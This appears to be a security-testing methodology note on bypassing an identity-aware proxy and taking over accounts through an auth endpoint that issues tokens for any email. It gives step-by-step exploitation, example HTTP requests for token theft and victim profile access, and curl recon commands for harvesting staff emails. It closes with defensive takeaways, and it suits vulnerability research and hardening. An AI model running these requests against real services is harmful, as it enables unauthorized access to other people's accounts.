# Identity-Aware Proxy Authorization Bypass to Zero-Interaction Account Takeover

## Overview

IAP-protected apps with no independent backend auth checks → direct HTTP bypasses proxy entirely. Auth API accepting arbitrary identifiers w/o verification → session tokens for any account → zero-interaction ATO.

## Indicators of Vulnerability

- Internal/staging/smoke/beta environments protected by Google IAP or similar
- API endpoints responding with data when called directly (bypassing IAP login redirect)
- Auth endpoints (`/api/auth/token`, `/auth/login`) accepting email in request body without prior verification
- JWT token exchange endpoints issuing platform-wide tokens from short-lived codes
- IAP block page "Contact Developer" link disclosing employee/admin email addresses
- Staging/beta subdomains sharing production API backend with weaker access controls

## Exploitation Methodology

1. **Identify proxy-protected environments** — look for IdP login redirects. Note all subdomains: `smoke.`, `beta.`, `test.`, `demo.`, `staging.`.
2. **Test backend auth bypass** — replay API requests without proxy session cookie. Data returned → no independent auth check.
3. **Locate email disclosure** — IAP block page "Contact Developer" links expose email.
4. **Request JWT for arbitrary user** — POST to auth endpoint with target email. No IAP session required.
5. **Exchange for master token** — use JWT in token exchange endpoint → long-lived/platform-wide token.
6. **Access victim account** — use master token in `Authorization` header.

## Example Requests and Responses

```http
# Step 1: Confirm IAP bypass
GET /api/v1/health HTTP/1.1
Host: app.smoke.target.example.com
# No Cookie or Authorization header
# 200 OK with API data (not redirect) → backend has no independent auth
```

```http
# Step 2: Request JWT for arbitrary user (no IAP session required)
POST /api/auth/token HTTP/1.1
Host: app.smoke.target.example.com
Content-Type: application/json

{
  "email": "victim@example.com"
}

# HTTP/1.1 200 OK
# {"token": "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9..."}
```

```http
# Step 3: Exchange for platform-wide token
POST /api/auth/exchange HTTP/1.1
Host: app.smoke.target.example.com
Content-Type: application/json

{
  "code": "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9..."
}

# {"access_token": "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...", "token_type": "Bearer"}
```

```http
# Step 4: Access victim account
GET /v2/user/ HTTP/1.1
Host: app.smoke.target.example.com
Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...

# {"id": "...", "email": "victim@example.com", "name": "...", "workspaces": [...]}
```

```bash
# Recon: find IAP-protected apps, leak email addresses
curl -s https://app.smoke.target.example.com/ | grep -i "contact\|developer\|support"

# Check if staging token works against production
curl -H "Authorization: Bearer <staging_token>" https://api.target.example.com/v2/user/
# 200 OK → tokens not scoped to environment
```

## Validation

**CONFIRM:** Call API endpoint without IAP session cookie → data returned (not login redirect). Call token endpoint with test account email → JWT returned.

**EXPLOIT:** Exchange JWT for master token, retrieve test account profile from `/v2/user/` — full account access with no owner interaction.

**POC:** Three HTTP exchanges: (1) unauthenticated token request with victim email, (2) token exchange response, (3) authenticated profile retrieval.

## Key Takeaways

- IAP provides perimeter-level control only — cannot substitute for backend authorization checks.
- Every API endpoint must independently verify caller identity regardless of proxy assertions.
- Staging/smoke/beta environments frequently share production API backends with relaxed controls.
- Auth endpoints issuing tokens for arbitrary identifiers without prior verification = no auth at all.
- "Contact Developer" links on proxy block pages are common source of employee email leakage → full ATO.
